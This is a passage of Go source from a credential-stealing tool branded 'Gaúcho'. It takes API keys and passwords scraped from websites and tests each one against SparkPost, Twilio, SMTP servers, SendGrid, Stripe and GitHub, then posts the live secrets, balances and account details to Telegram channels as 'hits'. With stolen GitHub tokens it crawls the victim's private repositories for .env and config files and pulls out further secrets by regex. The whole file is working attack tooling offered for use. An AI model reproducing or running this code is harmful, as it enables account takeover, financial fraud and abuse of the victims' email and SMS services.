		msg := fmt.Sprintf("⚜️ <b>Gaúcho</b> ⚜️\n━━━━━━━━━━━━━━━━━\n\n🔴 <b>HIT #%d │ ⚡ SPARKPOST ⚡</b>\n<b>❌ INVALIDE ❌</b>\n\n"+
			"🌐 <code>%s</code>\n📁 <code>%s</code>\n\n"+
			"🔑 <code>%s</code>\n\n❌ %s\n⏱️ %s",
			hitID, r.Url, r.Path, key, errMsg, ts())
		s.sendHTML(s.cfg.InvalidHitsChannelID, msg)
		printTs("\033[31m[INVALID]\033[0m Sparkpost at \033[36m%s\033[0m × (%s)", r.Url, errMsg)
		return
	}

	var data map[string]interface{}
	json.Unmarshal([]byte(body), &data)
	results, _ := data["results"].(map[string]interface{})
	companyName := strOrDefault(results, "company_name", "N/A")
	planName := "N/A"
	if sub, ok := results["subscription"].(map[string]interface{}); ok {
		planName = strOrDefault(sub, "name", "N/A")
	}
	monthlyLimit := int(floatFromMap(results, "monthly_sending_limit"))

	msg := fmt.Sprintf("⚜️ <b>Gaúcho</b> ⚜️\n━━━━━━━━━━━━━━━━━\n\n"+
		"🟢 <b>HIT #%d │ ⚡ SPARKPOST ⚡</b>\n<b>✅ VÉRIFIÉ VALIDE ✅</b>\n\n"+
		"🔗 <b>URL:</b> <code>%s</code>\n"+
		"📂 <b>Path:</b> <code>%s</code>\n\n"+
		"🔑 <b>API Key:</b>\n<code>%s</code>\n\n"+
		"🏢 <b>Société:</b> %s\n"+
		"💼 <b>Plan:</b> %s\n"+
		"📊 <b>Limite mensuelle:</b> %d\n\n"+
		"⏱️ %s",
		hitID, r.Url, r.Path, key, companyName, planName, monthlyLimit, ts())
	s.sendHTML(s.cfg.ValidHitsChannelID, msg)
	printTs("\033[32m[VALID]\033[0m Sparkpost at \033[36m%s\033[0m", r.Url)
}

// ─── Twilio ───────────────────────────────────────────────────────────────

func (s *Service) validateTwilio(r *models.ScrapingResult) {
	hitID := s.nextHit()
	sid := r.TwilioAccountSid
	token := r.TwilioAuthToken

	url := fmt.Sprintf("https://api.twilio.com/2010-04-01/Accounts/%s.json", sid)
	body, status, err := s.httpGetBasicAuth(url, sid, token)
	if err != nil || status != 200 {
		errMsg := fmt.Sprintf("HTTP %d", status)
		if err != nil {
			errMsg = err.Error()
		}
		msg := fmt.Sprintf("⚜️ <b>Gaúcho</b> ⚜️\n━━━━━━━━━━━━━━━━━\n\n🔴 <b>HIT #%d │ 📱 TWILIO 📱</b>\n<b>❌ INVALIDE ❌</b>\n\n"+
			"🌐 <code>%s</code>\n📁 <code>%s</code>\n\n"+
			"🆔 <code>%s</code>\n🔑 <code>%s</code>\n\n❌ %s\n⏱️ %s",
			hitID, r.Url, r.Path, sid, token, errMsg, ts())
		s.sendHTML(s.cfg.InvalidHitsChannelID, msg)
		printTs("\033[31m[INVALID]\033[0m Twilio at \033[36m%s\033[0m × (%s)", r.Url, errMsg)
		return
	}

	var acct map[string]interface{}
	json.Unmarshal([]byte(body), &acct)
	friendlyName := strOrDefault(acct, "friendly_name", "N/A")
	acctStatus := strOrDefault(acct, "status", "N/A")
	acctType := strOrDefault(acct, "type", "N/A")

	// Balance
	balURL := fmt.Sprintf("https://api.twilio.com/2010-04-01/Accounts/%s/Balance.json", sid)
	balBody, balStatus, _ := s.httpGetBasicAuth(balURL, sid, token)
	balance := "N/A"
	if balStatus == 200 {
		var bal map[string]interface{}
		json.Unmarshal([]byte(balBody), &bal)
		balance = fmt.Sprintf("%s %s", strOrDefault(bal, "balance", "0"), strOrDefault(bal, "currency", "USD"))
	}

	// Phone numbers
	numbersURL := fmt.Sprintf("https://api.twilio.com/2010-04-01/Accounts/%s/IncomingPhoneNumbers.json", sid)
	numbersBody, numbersStatus, _ := s.httpGetBasicAuth(numbersURL, sid, token)
	numbers := []string{}
	if numbersStatus == 200 {
		var nd map[string]interface{}
		json.Unmarshal([]byte(numbersBody), &nd)
		if list, ok := nd["incoming_phone_numbers"].([]interface{}); ok {
			for _, n := range list {
				if m, ok := n.(map[string]interface{}); ok {
					if num, ok := m["phone_number"].(string); ok {
						numbers = append(numbers, num)
					}
				}
			}
		}
	}
	numbersStr := "Aucun"
	if len(numbers) > 0 {
		numbersStr = strings.Join(numbers[:min(5, len(numbers))], ", ")
	}

	msg := fmt.Sprintf("⚜️ <b>Gaúcho</b> ⚜️\n━━━━━━━━━━━━━━━━━\n\n"+
		"🟢 <b>HIT #%d │ 📱 TWILIO 📱</b>\n<b>✅ VÉRIFIÉ VALIDE ✅</b>\n\n"+
		"🔗 <b>URL:</b> <code>%s</code>\n"+
		"📂 <b>Path:</b> <code>%s</code>\n\n"+
		"🆔 <b>Account SID:</b>\n<code>%s</code>\n"+
		"🔑 <b>Auth Token:</b>\n<code>%s</code>\n\n"+
		"👤 <b>Nom:</b> %s\n"+
		"📊 <b>Status:</b> %s | <b>Type:</b> %s\n"+
		"💰 <b>Solde:</b> %s\n"+
		"📱 <b>Numéros:</b> %s\n\n"+
		"⏱️ %s",
		hitID, r.Url, r.Path, sid, token, friendlyName, acctStatus, acctType, balance, numbersStr, ts())
	s.sendHTML(s.cfg.ValidHitsChannelID, msg)
	printTs("\033[32m[VALID]\033[0m Twilio at \033[36m%s\033[0m", r.Url)
}

// ─── SMTP ─────────────────────────────────────────────────────────────────

// ─── Smart SMTP routing ───────────────────────────────────────────────────

func (s *Service) validateSMTP(r *models.ScrapingResult) {
	if r.SmtpMailHost == "" || r.SmtpMailPassword == "" {
		return
	}

	// Smart routing: if password is an API key, validate via API instead of SMTP connect
	pass := r.SmtpMailPassword

	// SendGrid: SG.xxx key or smtp.sendgrid.net host
	if strings.HasPrefix(pass, "SG.") || strings.Contains(r.SmtpMailHost, "sendgrid") {
		if strings.HasPrefix(pass, "SG.") {
			clone := *r
			clone.SendGridApiKey = pass
			s.validateSendGridSMTP(&clone)
			return
		}
	}

	// Mailgun: key-xxx
	if (strings.HasPrefix(pass, "key-") || strings.HasPrefix(pass, "pubkey-")) &&
		(strings.Contains(r.SmtpMailHost, "mailgun") || r.MailgunApiKey != "") {
		clone := *r
		clone.MailgunApiKey = pass
		s.validateMailgun(&clone)
		return
	}

	// Brevo (sendinblue): xkeysib-
	if strings.HasPrefix(pass, "xkeysib-") {
		clone := *r
		clone.BrevoApiKey = pass
		s.validateBrevo(&clone)
		return
	}

	// Standard SMTP connection test
	s.validateSMTPDirect(r)
}

func (s *Service) smtpEnvBlock(r *models.ScrapingResult) string {
	port := r.SmtpMailPort
	if port == "" {
		port = "587"
	}
	enc := r.SmtpMailEncryption
	if enc == "" {
		enc = "tls"
	}
	block := fmt.Sprintf(
		"<code>MAIL_HOST=%s</code>\n"+
		"<code>MAIL_PORT=%s</code>\n"+
		"<code>MAIL_USERNAME=%s</code>\n"+
		"<code>MAIL_PASSWORD=%s</code>\n"+
		"<code>MAIL_ENCRYPTION=%s</code>\n",
		r.SmtpMailHost, port, r.SmtpMailUsername, r.SmtpMailPassword, enc)
	if smtpFrom(r) != "" {
		block += fmt.Sprintf("<code>MAIL_FROM_ADDRESS=%s</code>\n", smtpFrom(r))
	}
	if r.SmtpMailFromName != "" {
		block += fmt.Sprintf("<code>MAIL_FROM_NAME=%s</code>\n", r.SmtpMailFromName)
	}
	return block
}

// validateSendGridSMTP validates SendGrid when found via SMTP discovery
func (s *Service) validateSendGridSMTP(r *models.ScrapingResult) {
	hitID := s.nextHit()
	headers := map[string]string{"Authorization": "Bearer " + r.SendGridApiKey}
	body, status, err := s.httpGet("https://api.sendgrid.com/v3/user/account", headers)
	if err != nil || status != 200 {
		errMsg := fmt.Sprintf("HTTP %d", status)
		if err != nil {
			errMsg = err.Error()
		}
		msg := fmt.Sprintf("⚜️ <b>Gaúcho</b> ⚜️\n━━━━━━━━━━━━━━━━━\n\n🔴 <b>HIT #%d │ 💌 SENDGRID 💌</b>\n<b>❌ INVALIDE ❌</b>\n\n"+
			"🌐 <code>%s</code>\n📁 <code>%s</code>\n\n"+
			"%s\n❌ %s\n⏱️ %s",
			hitID, r.Url, r.Path, s.smtpEnvBlock(r), errMsg, ts())
		s.sendHTML(s.cfg.InvalidHitsChannelID, msg)
		return
	}

	var acct map[string]interface{}
	json.Unmarshal([]byte(body), &acct)
	acctType := strOrDefault(acct, "type", "unknown")

	credBody, credStatus, _ := s.httpGet("https://api.sendgrid.com/v3/user/credits", headers)
	quotaStr := "N/A"
	if credStatus == 200 {
		var credits map[string]interface{}
		json.Unmarshal([]byte(credBody), &credits)
		total := intFromMap(credits, "total")
		remain := intFromMap(credits, "remain")
		used := intFromMap(credits, "used")
		quotaStr = fmt.Sprintf("%d used / %d total (%d remaining)", used, total, remain)
	}

	sendersBody, sendersStatus, _ := s.httpGet("https://api.sendgrid.com/v3/verified_senders", headers)
	froms := []string{}
	if sendersStatus == 200 {
		var sd map[string]interface{}
		json.Unmarshal([]byte(sendersBody), &sd)
		if results, ok := sd["results"].([]interface{}); ok {
			for _, res := range results {
				if m, ok := res.(map[string]interface{}); ok {
					if fe, ok := m["from_email"].(string); ok && fe != "" {
						froms = append(froms, fe)
					}
				}
			}
		}
	}
	fromStr := smtpFrom(r)
	if fromStr == "" && len(froms) > 0 {
		fromStr = strings.Join(froms[:min(5, len(froms))], ", ")
	}

	msg := fmt.Sprintf("⚜️ <b>Gaúcho</b> ⚜️\n━━━━━━━━━━━━━━━━━\n\n"+
		"🟢 <b>HIT #%d │ 💌 SENDGRID SMTP 💌</b>\n<b>✅ VÉRIFIÉ VALIDE ✅</b>\n\n"+
		"🔗 <b>URL:</b> <code>%s</code>\n"+
		"📂 <b>Path:</b> <code>%s</code>\n\n"+
		"%s\n"+
		"💼 <b>Type compte:</b> %s\n"+
		"📊 <b>Quota:</b> %s\n"+
		"📬 <b>Senders vérifiés:</b> %s\n\n"+
		"⏱️ %s",
		hitID, r.Url, r.Path, s.smtpEnvBlock(r),
		acctType, quotaStr, fromStr, ts())
	s.sendHTML(s.cfg.ValidHitsChannelID, msg)
	printTs("\033[32m[VALID]\033[0m SendGrid at \033[36m%s\033[0m | Company: %s", r.Url, acctType)
}

func (s *Service) validateSMTPDirect(r *models.ScrapingResult) {
	hitID := s.nextHit()
	serviceType := detectSMTPService(r.SmtpMailHost)

	validPort := 0
	authFailed := false
	var lastErrMsg string
	for _, port := range []int{587, 465, 25} {
		err := testSMTPConnection(r.SmtpMailHost, port, r.SmtpMailUsername, r.SmtpMailPassword)
		if err == nil {
			validPort = port
			break
		}
		errStr := err.Error()
		lastErrMsg = errStr
		if strings.Contains(errStr, "i/o timeout") ||
			strings.Contains(errStr, "connection refused") ||
			strings.Contains(errStr, "dial tcp") ||
			strings.Contains(errStr, "connectex") {
			continue
		}
		// Print SMTP auth failure details like C# screenshot
		printTs("\033[33m[SMTP]\033[0m Auth failed %s:%d: %s", r.SmtpMailHost, port, errStr)
		if strings.Contains(errStr, "authentication") ||
			strings.Contains(errStr, "535") ||
			strings.Contains(errStr, "534") ||
			strings.Contains(errStr, "Username and Password not accepted") {
			authFailed = true
			break
		}
	}

	if authFailed {
		msg := fmt.Sprintf("⚜️ <b>Gaúcho</b> ⚜️\n━━━━━━━━━━━━━━━━━\n\n🔴 <b>HIT #%d │ ✉️ SMTP ✉️</b>\n<b>❌ AUTH ÉCHOUÉ ❌</b>\n\n"+
			"🔗 <b>URL:</b> <code>%s</code>\n📂 <b>Path:</b> <code>%s</code>\n\n"+
			"%s\n❌ Auth refusée\n⏱️ %s",
			hitID, r.Url, r.Path, s.smtpEnvBlock(r), ts())
		s.sendHTML(s.cfg.InvalidHitsChannelID, msg)
		printTs("\033[31m[INVALID]\033[0m SMTP at \033[36m%s\033[0m × (auth failed)", r.Url)
		return
	}

	if validPort == 0 {
		msg := fmt.Sprintf("⚜️ <b>Gaúcho</b> ⚜️\n━━━━━━━━━━━━━━━━━\n\n"+
			"🟡 <b>HIT #%d │ ✉️ SMTP ✉️</b>\n<b>⚠️ NON VÉRIFIÉ (réseau)</b>\n\n"+
			"🔗 <b>URL:</b> <code>%s</code>\n📂 <b>Path:</b> <code>%s</code>\n\n"+
			"%s\n"+
			"🏷️ <b>Service:</b> %s\n\n"+
			"⚠️ Ports 587/465/25 injoignables (firewall?)\n"+
			"📵 <i>%s</i>\n⏱️ %s",
			hitID, r.Url, r.Path, s.smtpEnvBlock(r),
			serviceType, lastErrMsg, ts())
		s.sendHTML(s.cfg.ValidHitsChannelID, msg)
		printTs("\033[33m[INVALID]\033[0m SMTP at \033[36m%s\033[0m × (auth failed on all ports)", r.Url)
		return
	}

	port := r.SmtpMailPort
	if port == "" {
		port = fmt.Sprintf("%d", validPort)
	}
	msg := fmt.Sprintf("⚜️ <b>Gaúcho</b> ⚜️\n━━━━━━━━━━━━━━━━━\n\n"+
		"🟢 <b>HIT #%d │ ✉️ SMTP ✉️</b>\n<b>✅ VÉRIFIÉ VALIDE ✅</b>\n\n"+
		"🔗 <b>URL:</b> <code>%s</code>\n📂 <b>Path:</b> <code>%s</code>\n\n"+
		"%s\n"+
		"🔌 <b>Port valide:</b> %d\n"+
		"🏷️ <b>Service:</b> %s\n\n"+
		"⏱️ %s",
		hitID, r.Url, r.Path, s.smtpEnvBlock(r),
		validPort, serviceType, ts())
	s.sendHTML(s.cfg.ValidHitsChannelID, msg)
	printTs("\033[32m[VALID]\033[0m SMTP at \033[36m%s\033[0m | Port: %d | Service: %s", r.Url, validPort, serviceType)
}

// smtpFrom returns SmtpMailFrom, falling back to SmtpMailUsername if From is empty
func smtpFrom(r *models.ScrapingResult) string {
	if r.SmtpMailFrom != "" {
		return r.SmtpMailFrom
	}
	return r.SmtpMailUsername
}

func testSMTPConnection(host string, port int, user, pass string) error {
	addr := fmt.Sprintf("%s:%d", host, port)
	conn, err := net.DialTimeout("tcp", addr, 8*time.Second)
	if err != nil {
		return err
	}
	conn.Close()

	// Try actual auth
	c, err := smtp.Dial(addr)
	if err != nil {
		return err
	}
	defer c.Close()
	if err := c.StartTLS(&tls.Config{InsecureSkipVerify: true}); err != nil {
		// Some servers don't support STARTTLS on 587, try plain
	}
	if err := c.Auth(smtp.PlainAuth("", user, pass, host)); err != nil {
		return err
	}
	return nil
}

func detectSMTPService(host string) string {
	h := strings.ToLower(host)
	switch {
	case strings.Contains(h, "sendgrid"):
		return "📨 SendGrid SMTP"
	case strings.Contains(h, "mailgun"):
		return "🔫 Mailgun SMTP"
	case strings.Contains(h, "brevo") || strings.Contains(h, "sendinblue"):
		return "🔵 Brevo SMTP"
	case strings.Contains(h, "postmark"):
		return "📮 Postmark SMTP"
	case strings.Contains(h, "sparkpost"):
		return "⚡ SparkPost SMTP"
	case strings.Contains(h, "gmail") || strings.Contains(h, "google"):
		return "📧 Gmail SMTP"
	case strings.Contains(h, "outlook") || strings.Contains(h, "office365") || strings.Contains(h, "hotmail"):
		return "📧 Outlook/Office365"
	case strings.Contains(h, "amazonaws"):
		return "☁️ AWS SES SMTP"
	case strings.Contains(h, "ovh"):
		return "📧 OVH SMTP"
	case strings.Contains(h, "infomaniak"):
		return "📧 Infomaniak SMTP"
	default:
		return "📧 SMTP Générique"
	}
}

// ─── Stripe ───────────────────────────────────────────────────────────────

func (s *Service) validateStripe(r *models.ScrapingResult) {
	hitID := s.nextHit()
	key := r.StripeSecretKey
	headers := map[string]string{"Authorization": "Bearer " + key}

	body, status, err := s.httpGet("https://api.stripe.com/v1/balance", headers)
	if err != nil || status != 200 {
		errMsg := fmt.Sprintf("HTTP %d", status)
		if err != nil {
			errMsg = err.Error()
		}
		msg := fmt.Sprintf("⚜️ <b>Gaúcho</b> ⚜️\n━━━━━━━━━━━━━━━━━\n\n🔴 <b>HIT #%d │ 💎 STRIPE 💎</b>\n<b>❌ INVALIDE ❌</b>\n\n"+
			"🌐 <code>%s</code>\n📁 <code>%s</code>\n\n"+
			"🔑 <code>%s</code>\n\n❌ %s\n⏱️ %s",
			hitID, r.Url, r.Path, key, errMsg, ts())
		s.sendHTML(s.cfg.InvalidHitsChannelID, msg)
		printTs("\033[31m[INVALID]\033[0m Stripe at \033[36m%s\033[0m × (%s)", r.Url, errMsg)
		return
	}

	var bal map[string]interface{}
	json.Unmarshal([]byte(body), &bal)

	balances := []string{}
	if available, ok := bal["available"].([]interface{}); ok {
		for _, a := range available {
			if m, ok := a.(map[string]interface{}); ok {
				amount := floatFromMap(m, "amount") / 100
				currency := strings.ToUpper(strOrDefault(m, "currency", "usd"))
				balances = append(balances, fmt.Sprintf("%.2f %s", amount, currency))
			}
		}
	}
	if len(balances) == 0 {
		balances = []string{"0.00 USD"}
	}

	// Get account info
	acctBody, acctStatus, _ := s.httpGet("https://api.stripe.com/v1/account", headers)
	businessName := "N/A"
	country := "N/A"
	if acctStatus == 200 {
		var acct map[string]interface{}
		json.Unmarshal([]byte(acctBody), &acct)
		businessName = strOrDefault(acct, "business_name", strOrDefault(acct, "display_name", "N/A"))
		country = strOrDefault(acct, "country", "N/A")
	}

	msg := fmt.Sprintf("⚜️ <b>Gaúcho</b> ⚜️\n━━━━━━━━━━━━━━━━━\n\n"+
		"🟢 <b>HIT #%d │ 💎 STRIPE 💎</b>\n<b>✅ VÉRIFIÉ VALIDE ✅</b>\n\n"+
		"🔗 <b>URL:</b> <code>%s</code>\n"+
		"📂 <b>Path:</b> <code>%s</code>\n\n"+
		"🔑 <b>Secret Key:</b>\n<code>%s</code>\n"+
		"🔓 <b>Public Key:</b>\n<code>%s</code>\n\n"+
		"🏢 <b>Société:</b> %s\n"+
		"🌍 <b>Pays:</b> %s\n"+
		"💰 <b>Solde:</b> %s\n\n"+
		"⏱️ %s",
		hitID, r.Url, r.Path,
		key, r.StripePublishableKey,
		businessName, country, strings.Join(balances, " | "), ts())
	s.sendHTML(s.cfg.ValidHitsChannelID, msg)
	printTs("\033[32m[VALID]\033[0m Stripe at \033[36m%s\033[0m", r.Url)
}

// ─── GitHub ───────────────────────────────────────────────────────────────

func (s *Service) validateGitHub(r *models.ScrapingResult) {
	hitID := s.nextHit()
	token := r.GitHubAccessToken
	headers := map[string]string{
		"Authorization": "token " + token,
		"Accept":        "application/vnd.github.v3+json",
	}

	body, status, err := s.httpGet("https://api.github.com/user", headers)
	if err != nil || status != 200 {
		errMsg := fmt.Sprintf("HTTP %d", status)
		if err != nil {
			errMsg = err.Error()
		}
		msg := fmt.Sprintf("⚜️ <b>Gaúcho</b> ⚜️\n━━━━━━━━━━━━━━━━━\n\n🔴 <b>HIT #%d │ 🐙 GITHUB 🐙</b>\n<b>❌ INVALIDE ❌</b>\n\n"+
			"🌐 <code>%s</code>\n📁 <code>%s</code>\n\n"+
			"🔑 <code>%s</code>\n\n❌ %s\n⏱️ %s",
			hitID, r.Url, r.Path, token, errMsg, ts())
		s.sendHTML(s.cfg.InvalidHitsChannelID, msg)
		return
	}

	var user map[string]interface{}
	json.Unmarshal([]byte(body), &user)
	login := strOrDefault(user, "login", "N/A")
	email := strOrDefault(user, "email", "")
	name := strOrDefault(user, "name", "")
	repoCount := int(floatFromMap(user, "public_repos"))
	privateRepos := int(floatFromMap(user, "total_private_repos"))
	followers := int(floatFromMap(user, "followers"))

	// Get token scopes from response header (check via a HEAD request)
	scopes := s.getGitHubScopes(token)

	// List repos for crawling (up to 100)
	reposBody, reposStatus, _ := s.httpGet(
		fmt.Sprintf("https://api.github.com/user/repos?per_page=100&sort=updated&type=all"),
		headers)

	var repoList []map[string]interface{}
	foundCreds := []string{}
	crawledCount := 0

	if reposStatus == 200 {
		json.Unmarshal([]byte(reposBody), &repoList)
		crawledCount = len(repoList)

		// Crawl each repo for credential files
		for _, repo := range repoList {
			fullName, _ := repo["full_name"].(string)
			if fullName == "" {
				continue
			}
			creds := s.crawlGitHubRepo(fullName, token, headers)
			foundCreds = append(foundCreds, creds...)
			if len(foundCreds) >= 20 {
				break // cap to avoid spam
			}
		}
	}

	// Build repo names list
	repoNames := []string{}
	for i, repo := range repoList {
		if i >= 10 {
			break
		}
		if n, ok := repo["name"].(string); ok {
			private := ""
			if priv, ok := repo["private"].(bool); ok && priv {
				private = " 🔒"
			}
			repoNames = append(repoNames, n+private)
		}
	}

	// Format email/name
	identity := login
	if name != "" {
		identity = fmt.Sprintf("%s (%s)", login, name)
	}
	if email != "" {
		identity += " | " + email
	}

	credSection := ""
	if len(foundCreds) > 0 {
		credSection = fmt.Sprintf("\n\n🔍 <b>CREDENTIALS TROUVÉS (%d):</b>\n%s",
			len(foundCreds), strings.Join(foundCreds[:min(15, len(foundCreds))], "\n"))
	}

	repoSection := ""
	if len(repoNames) > 0 {
		repoSection = fmt.Sprintf("\n📂 <b>Repos récents:</b> %s", strings.Join(repoNames, ", "))
		if len(repoList) > 10 {
			repoSection += fmt.Sprintf(" (+%d)", len(repoList)-10)
		}
	}

	msg := fmt.Sprintf("⚜️ <b>Gaúcho</b> ⚜️\n━━━━━━━━━━━━━━━━━\n\n"+
		"🟢 <b>HIT #%d │ 🐙 GITHUB 🐙</b>\n<b>✅ VÉRIFIÉ VALIDE ✅</b>\n\n"+
		"🔗 <b>URL:</b> <code>%s</code>\n"+
		"📂 <b>Path:</b> <code>%s</code>\n\n"+
		"🔑 <b>Token:</b>\n<code>%s</code>\n\n"+
		"👤 <b>Identité:</b> %s\n"+
		"📁 <b>Repos publics:</b> %d | 🔒 Privés: %d\n"+
		"👥 <b>Followers:</b> %d\n"+
		"🛡️ <b>Scopes:</b> %s\n"+
		"🔎 <b>Crawlés:</b> %d repo(s)%s%s\n\n"+
		"⏱️ %s",
		hitID, r.Url, r.Path, token,
		identity, repoCount, privateRepos, followers,
		scopes, crawledCount, repoSection, credSection, ts())
	s.sendHTML(s.cfg.ValidHitsChannelID, msg)
}

// getGitHubScopes fetches the token scopes via X-OAuth-Scopes header
func (s *Service) getGitHubScopes(token string) string {
	req, err := http.NewRequest("HEAD", "https://api.github.com/user", nil)
	if err != nil {
		return "N/A"
	}
	req.Header.Set("Authorization", "token "+token)
	req.Header.Set("Accept", "application/vnd.github.v3+json")
	resp, err := s.client.Do(req)
	if err != nil {
		return "N/A"
	}
	defer resp.Body.Close()
	scopes := resp.Header.Get("X-OAuth-Scopes")
	if scopes == "" {
		return "N/A"
	}
	return scopes
}

// crawlGitHubRepo scans a repo's default branch for credential files
func (s *Service) crawlGitHubRepo(fullName, token string, headers map[string]string) []string {
	var found []string

	// Get repo tree (flat)
	treeBody, treeStatus, _ := s.httpGet(
		fmt.Sprintf("https://api.github.com/repos/%s/git/trees/HEAD?recursive=1", fullName),
		headers)
	if treeStatus != 200 {
		return found
	}

	var tree map[string]interface{}
	json.Unmarshal([]byte(treeBody), &tree)

	items, _ := tree["tree"].([]interface{})
	credFiles := []string{".env", ".env.local", ".env.production", "config.json",
		"config.yml", "config.yaml", ".htpasswd", "wp-config.php",
		"settings.py", "database.yml", "secrets.yml"}

	for _, item := range items {
		m, ok := item.(map[string]interface{})
		if !ok {
			continue
		}
		filePath, _ := m["path"].(string)
		fileType, _ := m["type"].(string)
		if fileType != "blob" {
			continue
		}
		// Check if it matches a sensitive file name
		baseName := filePath
		if idx := strings.LastIndex(filePath, "/"); idx >= 0 {
			baseName = filePath[idx+1:]
		}
		for _, cf := range credFiles {
			if strings.EqualFold(baseName, cf) {
				// Fetch the file content
				contentBody, contentStatus, _ := s.httpGet(
					fmt.Sprintf("https://api.github.com/repos/%s/contents/%s", fullName, filePath),
					headers)
				if contentStatus == 200 {
					var content map[string]interface{}
					json.Unmarshal([]byte(contentBody), &content)
					if encoding, ok := content["encoding"].(string); ok && encoding == "base64" {
						if b64, ok := content["content"].(string); ok {
							// Extract key patterns from the decoded content
							b64 = strings.ReplaceAll(b64, "\n", "")
							decoded, decErr := decodeBase64(b64)
							if decErr == nil {
								creds := extractCredsFromContent(decoded)
								if len(creds) > 0 {
									entry := fmt.Sprintf("📄 <code>%s/%s</code>:\n%s",
										fullName, filePath, strings.Join(creds[:min(5, len(creds))], "\n"))
									found = append(found, entry)
								}
							}
						}
					}
				}
				break
			}
		}
		if len(found) >= 10 {
			break
		}
	}
	return found
}

// extractCredsFromContent finds key-value credential patterns in raw file content
func extractCredsFromContent(content string) []string {
	var results []string
	patterns := []string{
		`(?i)(AWS_ACCESS_KEY_ID|AKIA[A-Z0-9]{16})[^\S\r\n]*[:=][^\S\r\n]*([A-Z0-9]{20})`,
		`(?i)(AWS_SECRET_ACCESS_KEY|aws_secret)[^\S\r\n]*[:=][^\S\r\n]*([A-Za-z0-9+/]{40})`,
		`(?i)(SENDGRID_API_KEY|SG\.[A-Za-z0-9_-]{22}\.[A-Za-z0-9_-]{43})`,
		`(?i)(MAIL_PASSWORD|smtp_password)[^\S\r\n]*[:=][^\S\r\n]*["']?([^"'\r\n]{8,})`,
		`(?i)(DB_PASSWORD|DATABASE_PASSWORD|MYSQL_PASSWORD)[^\S\r\n]*[:=][^\S\r\n]*["']?([^"'\r\n]{4,})`,
		`(?i)(SECRET_KEY|APP_KEY|API_KEY|AUTH_TOKEN|ACCESS_TOKEN)[^\S\r\n]*[:=][^\S\r\n]*["']?([A-Za-z0-9_+/\-]{20,})`,
		`(?i)(STRIPE_SECRET|sk_live_[A-Za-z0-9]{24,})`,
		`ghp_[A-Za-z0-9]{36}`,
	}
	for _, pat := range patterns {
		re := regexp.MustCompile(pat)
		matches := re.FindAllString(content, 3)
		for _, m := range matches {
			// Truncate long values
			if len(m) > 120 {
				m = m[:120] + "..."
			}
			results = append(results, "<code>"+escapeHTML(m)+"</code>")
		}
	}
	return results
}

func decodeBase64(s string) (string, error) {
	b, err := base64.StdEncoding.DecodeString(s)
	if err != nil {
		// try URL encoding
		b, err = base64.URLEncoding.DecodeString(s)
	}
	return string(b), err
}

func escapeHTML(s string) string {
	s = strings.ReplaceAll(s, "&", "&amp;")
	s = strings.ReplaceAll(s, "<", "&lt;")
	s = strings.ReplaceAll(s, ">", "&gt;")
	return s
}

// ─── Raw hit senders (for services without API validator) ─────────────────

// sendRawHit sends a hit directly to ValidHitsChannelID without API validation
func (s *Service) sendRawHit(r *models.ScrapingResult, service, label, value string) {
	hitID := s.nextHit()
	var keyLine string
	if value != "" {
		keyLine = fmt.Sprintf("\n%s:\n<code>%s</code>\n", label, value)
	} else {
		keyLine = "\n" + label + "\n"
	}
	msg := fmt.Sprintf("⚜️ <b>Gaúcho</b> ⚜️\n━━━━━━━━━━━━━━━━━\n\n"+
		"🟡 <b>HIT #%d — %s</b> (non validé)\n\n"+
		"🔗 <b>URL:</b> <code>%s</code>\n"+
		"📂 <b>Path:</b> <code>%s</code>\n%s\n"+
		"⏱️ %s",
		hitID, strings.ToUpper(service), r.Url, r.Path, keyLine, ts())
	s.sendHTML(s.cfg.ValidHitsChannelID, msg)
}

// sendRawFallback sends any hit that doesn't match known types
func (s *Service) sendRawFallback(r *models.ScrapingResult) {
	if !r.HasCredentials() {
		return
	}
	hitID := s.nextHit()
	// Build a summary of all non-empty fields
	lines := []string{}
	if r.AKIA != "" {
		lines = append(lines, fmt.Sprintf("🔑 AKIA: <code>%s</code>", r.AKIA))
	}
	if r.SecretKey != "" {
		lines = append(lines, fmt.Sprintf("🗝️ Secret: <code>%s</code>", r.SecretKey))
	}
	if r.SendGridApiKey != "" {
		lines = append(lines, fmt.Sprintf("📨 SendGrid: <code>%s</code>", r.SendGridApiKey))
	}
	if r.SmtpMailHost != "" {
		lines = append(lines, fmt.Sprintf("🖥️ SMTP: <code>%s</code> | 👤 <code>%s</code> | 🔑 <code>%s</code>",
			r.SmtpMailHost, r.SmtpMailUsername, r.SmtpMailPassword))
	}
	if r.TwilioAccountSid != "" {
		lines = append(lines, fmt.Sprintf("📱 Twilio SID: <code>%s</code> | Token: <code>%s</code>",
			r.TwilioAccountSid, r.TwilioAuthToken))
	}
	if r.StripeSecretKey != "" {
		lines = append(lines, fmt.Sprintf("💳 Stripe: <code>%s</code>", r.StripeSecretKey))
	}
	if r.GitHubAccessToken != "" {
		lines = append(lines, fmt.Sprintf("🐙 GitHub: <code>%s</code>", r.GitHubAccessToken))
	}
	if r.TwilioEncoded != "" {
		lines = append(lines, fmt.Sprintf("📱 Twilio Encoded: <code>%s</code>", r.TwilioEncoded))
	}
	if r.MandrillAppApiKey != "" {
		lines = append(lines, fmt.Sprintf("🔑 Mandrill: <code>%s</code>", r.MandrillAppApiKey))
	}
	if r.MailersendApiKey != "" {
		lines = append(lines, fmt.Sprintf("📨 Mailersend: <code>%s</code>", r.MailersendApiKey))
	}
	if r.EmailSmtpApiKey != "" {
		lines = append(lines, fmt.Sprintf("✉️ EmailSMTP: <code>%s</code>", r.EmailSmtpApiKey))
	}
	if r.XSMTPApiKey != "" {
		lines = append(lines, fmt.Sprintf("✉️ XSMTP: <code>%s</code>", r.XSMTPApiKey))
	}
	if r.NewMailgunApiKey != "" {
		lines = append(lines, fmt.Sprintf("📧 Mailgun: <code>%s</code>", r.NewMailgunApiKey))
	}
	if r.TencentAccessKey != "" {
		lines = append(lines, fmt.Sprintf("☁️ Tencent: <code>%s</code>", r.TencentAccessKey))
	}
	if len(lines) == 0 {
		return
	}
	msg := fmt.Sprintf("⚜️ <b>Gaúcho</b> ⚜️\n━━━━━━━━━━━━━━━━━\n\n"+
		"🟡 <b>HIT #%d — CREDENTIALS BRUTES</b>\n\n"+
		"🔗 <b>URL:</b> <code>%s</code>\n"+
		"📂 <b>Path:</b> <code>%s</code>\n\n"+
		"%s\n\n⏱️ %s",
		hitID, r.Url, r.Path, strings.Join(lines, "\n"), ts())
	s.sendHTML(s.cfg.ValidHitsChannelID, msg)
}

// ─── Telegram sender ──────────────────────────────────────────────────────

func (s *Service) sendHTML(chatID, msg string) {
	if chatID == "" || s.cfg.BotToken == "" {
		return
	}
	// Pre-truncate to avoid 400 errors with broken HTML tags
	if len(msg) > 4000 {
